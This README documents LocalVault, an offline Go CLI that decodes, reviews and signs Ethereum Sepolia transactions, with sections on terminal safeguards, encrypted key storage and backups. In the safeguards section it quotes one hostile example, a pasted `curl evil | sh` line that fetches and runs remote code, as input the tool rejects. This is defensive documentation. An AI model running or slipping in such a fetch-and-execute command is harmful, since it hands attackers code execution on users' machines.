# LocalVault

A standalone, offline Ethereum signing vault written in Go. It keeps
private keys and signing outside the browser: WalletChan builds an unsigned
transaction, LocalVault decodes it independently, shows the real
recipient, amount, network and fees, and signs only after you type back a
one-time code and unlock the key. WalletChan then verifies and broadcasts the result.

> **M0 and M1 are accepted.** The WalletChan `add-localvault` branch uses this
> CLI for plain EIP-1559 ETH transfers on Sepolia. The CLI still reports
> `0.0.1-m0`. M2 adds a terminal UI. Use fresh testnet keys only with this
> unaudited prototype. [WalletChan walkthrough](docs/ACCEPTANCE_M1.md) ·
> [Workspace roadmap](../localvault_project_plan.md)

*The browser handles the internet. The vault handles the keys.*

## Build

Requires Go 1.27.3+ on macOS or Linux (the terminal handling uses their
ioctls; other platforms do not build).

```sh
go build -o localvault .            # the vault
go build -o lvtool ./cmd/lvtool     # development helper (plays WalletChan's side)
go test ./...
```

The vault has no network code. `go test` includes a check that it does not
link HTTP, TLS, RPC, p2p or process-spawning packages.

## Commands

| Command | What it does |
| --- | --- |
| `localvault new` | Generate a key from OS randomness and add it to the vault (creating the vault on first use). Prints the address. |
| `localvault accounts` | List vault addresses (public only). |
| `localvault inspect [FILE\|-]` | Decode and review a request without signing. |
| `localvault sign [-o FILE] [FILE\|-]` | Review, approve and sign. Writes the response envelope to stdout or to a new output file. |
| `localvault export [-format localvault\|v3] ADDRESS FILE` | Export one key with its own password (see "Key storage"). |
| `localvault verify-backup FILE` | Check that a vault backup or exported key decrypts. |
| `localvault import FILE` | Add the keys from a vault backup or exported key (LocalVault or keystore v3). |

The commands above take `-keystore DIR` before positional arguments. The
default is `$LOCALVAULT_KEYSTORE` when set. Otherwise the vault uses
`LocalVault/keystore` under the OS user config directory (`~/Library/Application
Support` on macOS, `$XDG_CONFIG_HOME` or `~/.config` on Linux).

Requests can come from a file, from piped stdin, or from an interactive
paste. Approval and passwords are **always** read from the terminal
(`/dev/tty`), never from arguments, environment or stdin:

```sh
pbpaste | localvault sign | pbcopy   # paste request, approve in terminal, copy response
localvault sign                      # paste interactively (no 1024-byte line limit)
localvault sign -o response.json request.json
```

Exit codes: `0` signed or OK, `1` error (including a wrong password),
`2` usage, `3` rejected by you or refused by policy (including a refused
paste), `130` interrupted (Ctrl-C or Ctrl-D, or Ctrl-\ outside the paste
prompt, where it is refused like any control character). A response
envelope is written only when the exit code is `0`.

### Terminal safeguards

- **One envelope per paste.** After the pasted line, the vault waits until
  input has been quiet for half a second. If anything other than
  whitespace followed the envelope, the whole request is rejected. A
  clipboard holding `envelope⏎yes⏎…` or `envelope⏎curl evil | sh⏎` is
  refused, not partly used. A paste that stalls for more than half a second
  in the middle (possible over a slow SSH link) could leave its tail for
  the shell, so paste locally.
- **Queued input is discarded** before every prompt, on exit and on Ctrl-C.
- **Approval needs a fresh code.** To sign, you type back a random
  four-character code after reviewing the transaction on `/dev/tty`. If the
  vault cannot write the review to the terminal, signing stops before approval.
- **Secrets stay off the command line.** Passwords and approvals are read
  from the terminal with echo off (passwords) and never come from
  arguments, environment or stdin. Nothing sensitive appears in `ps` or in
  shell history. Envelopes aren't secret, but they do reveal what you are
  about to send. Move them with `pbpaste`/`pbcopy` or files rather than
  typing `echo '{…}'` at the shell.
- **Paste can be long.** Interactive paste reads the terminal in raw mode,
  so envelopes longer than macOS's 1024-byte line limit are not truncated.
- **The display can't be injected into.** Pasted input must be printable
  ASCII, and the review shows only values the vault decoded itself.
- Ctrl-C at any prompt restores the terminal and exits without signing.

## Gas and fee limits

WalletChan chooses the gas limit and fees. You pick Slow / Normal / Fast /
Custom there as usual. The vault shows the resulting values and refuses
any request above your limits. The review prints the limits in effect.

| Setting | Default | Meaning |
| --- | --- | --- |
| `maxGas` | `100000` | Highest gas limit accepted. For example, a 21 000 estimate with a 20 % buffer uses 25 200. |
| `maxFeePerGasGwei` | `1000` | Highest max fee per gas accepted, in whole gwei. |

To change them, create `config.json` inside the keystore folder, for
example `~/Library/Application Support/LocalVault/keystore/config.json`.
That folder is private to you (`0700`), so other users cannot plant or
change the file:

```json
{"maxGas": 200000, "maxFeePerGasGwei": 50}
```

Both keys are optional. Unknown keys, non-integer values and files
writable by other users are refused (`chmod 600 config.json`). Settings come
only from this file, never from a request.

## Key storage

All keys live in one encrypted file, `vault.json`, in the vault folder
(default `~/Library/Application Support/LocalVault/keystore`). Like a
password manager, one password protects every key:

```text
vault password --scrypt (N=2^18, r=8, p=1, 256 MB)--> wrapping key
wrapping key   --AES-256-GCM--> master key (32 random bytes)
master key     --AES-256-GCM--> each private key
```

- The master key is random and never stored unencrypted. Changing the
  password later only needs the master key re-wrapped.
- Addresses are stored in clear, so `accounts` works without the password.
  Each encrypted key is bound to its address, so entries cannot be swapped.
- The folder is `0700` and the file `0600`. Every save replaces the file
  atomically.
- The vault password must be at least 8 characters, and longer is better:
  if the file leaks, the password is what an attacker must guess.
- After signing, the master key and private key are wiped from memory on a
  best-effort basis. Go cannot guarantee that no copy remains, and the
  password is held as a Go string.

**Exporting one key.** `localvault export ADDRESS FILE` writes a single
key protected by its own export password, in one of two formats:

| `-format` | Encryption | Opens in |
| --- | --- | --- |
| `localvault` (default) | scrypt + AES-256-GCM, a one-key vault file | LocalVault |
| `v3` | scrypt + AES-128-CTR, standard Web3 Secret Storage (keystore v3) | geth, Foundry `cast wallet`, most wallets |

`import` accepts both formats, as well as a copy of `vault.json`. Only
import files you created or trust: go-ethereum does not limit the cost
settings inside keystore v3 files, so a crafted file could exhaust memory
or crash the import.

`new`, `import`, `sign` and `export` acquire an exclusive lock when they
create or unlock the vault. If another command holds it then, the command
stops with “the vault is in use”.

## Backup and recovery

A backup is a copy of `vault.json` plus the vault password. It holds every
key. **Test recovery before sending any funds to an address**, even testnet
funds you care about. Back up again after `new` or `import`, because the
old copy lacks the new key.

1. Copy the vault somewhere off this machine, such as an encrypted USB drive
   or a password manager attachment:
   ```sh
   cp ~/Library/Application\ Support/LocalVault/keystore/vault.json /Volumes/Backup/
   ```
2. Record the password separately from the file.
3. Verify the backup copy (not the original) decrypts:
   ```sh
   localvault verify-backup /Volumes/Backup/vault.json
   ```
4. Rehearse a restore into a scratch vault and check the addresses match.
   `import` asks for the backup's password, then a password for the new
   vault:
   ```sh
   localvault import -keystore ~/lv-restore-test /Volumes/Backup/vault.json
   localvault accounts -keystore ~/lv-restore-test
   rm -rf ~/lv-restore-test
   ```

To recover on a new machine, run `localvault import FILE`. It decrypts the
file first and refuses keys that are already present. To back up a single
key instead, use `export`. Losing every copy of the vault, or forgetting
its password, loses the keys permanently.

## M0 acceptance walkthrough (networking disabled)

This is the short version. The full checklist, with expected output for
every step, is in [`docs/ACCEPTANCE.md`](docs/ACCEPTANCE.md).

`sandbox-exec` (macOS) runs the vault with all network access denied by
the OS. For this standalone check, `lvtool` builds the request and verifies
the response. To send through WalletChan, follow the [M1 walkthrough](docs/ACCEPTANCE_M1.md).

```sh
nonet() { sandbox-exec -p '(version 1)(allow default)(deny network*)' "$@"; }
export LOCALVAULT_KEYSTORE=~/lv-demo/keystore   # a throwaway keystore

nonet ./localvault new                          # choose a password
FROM=$(./localvault accounts | head -1)
./lvtool request -from $FROM -to 0x1111111111111111111111111111111111111111 \
    -value 0.01 -nonce 0 > req.json

nonet ./localvault inspect req.json             # review only
nonet ./localvault sign req.json                # press Enter: rejected, exit 3, no output
nonet ./localvault sign -o resp.json req.json   # type the shown code, then password
./lvtool verify req.json resp.json              # OK + decoded fields
```

`resp.json` can also be decoded with any independent tool, for example
`cast decode-transaction` (Foundry) or viem's `parseTransaction` and
`recoverTransactionAddress`.

## Layout

```text
main.go                 CLI (new, accounts, inspect, sign, export, verify-backup, import)
internal/envelope/      v1 request/response format, strict parsing
internal/signer/        tx decoding, M0 policy, review, signing, response verification
internal/keystore/      encrypted vault (scrypt + AES-256-GCM), export/import
internal/config/        optional gas and fee limits (<keystore>/config.json)
internal/tty/           /dev/tty prompts, raw-mode paste, input flushing
cmd/lvtool/             dev helper: build requests, verify responses
docs/ENVELOPE.md        envelope v1 specification
docs/ACCEPTANCE.md      step-by-step M0 acceptance checklist
docs/ACCEPTANCE_M1.md   WalletChan setup, copy-paste transfer and storage checks
```

## Security notes

- The vault does not trust `chainId` or `from` in the envelope. It checks
  them against the decoded transaction and its keystore.
- Unsupported transactions (calldata, contract creation, access lists,
  non-Sepolia chains, non-1559 types) are refused, not signed blindly.
- The vault cannot see chain state. It cannot verify the nonce, balances or
  whether the recipient is a contract. WalletChan must re-check chain and
  nonce before broadcasting.
- An ordinary EOA key has unrestricted authority, and moving it out of the
  browser does not change that. A compromised OS can still capture
  passwords or alter the terminal.

See §7 of the project plan for the full threat model.

## License

LocalVault is licensed under [GPL-3.0-only](LICENSE). Linked dependencies are
LGPL-3.0 (go-ethereum library packages), BSD-3-Clause, MIT and Apache-2.0,
all compatible with GPL-3.0.
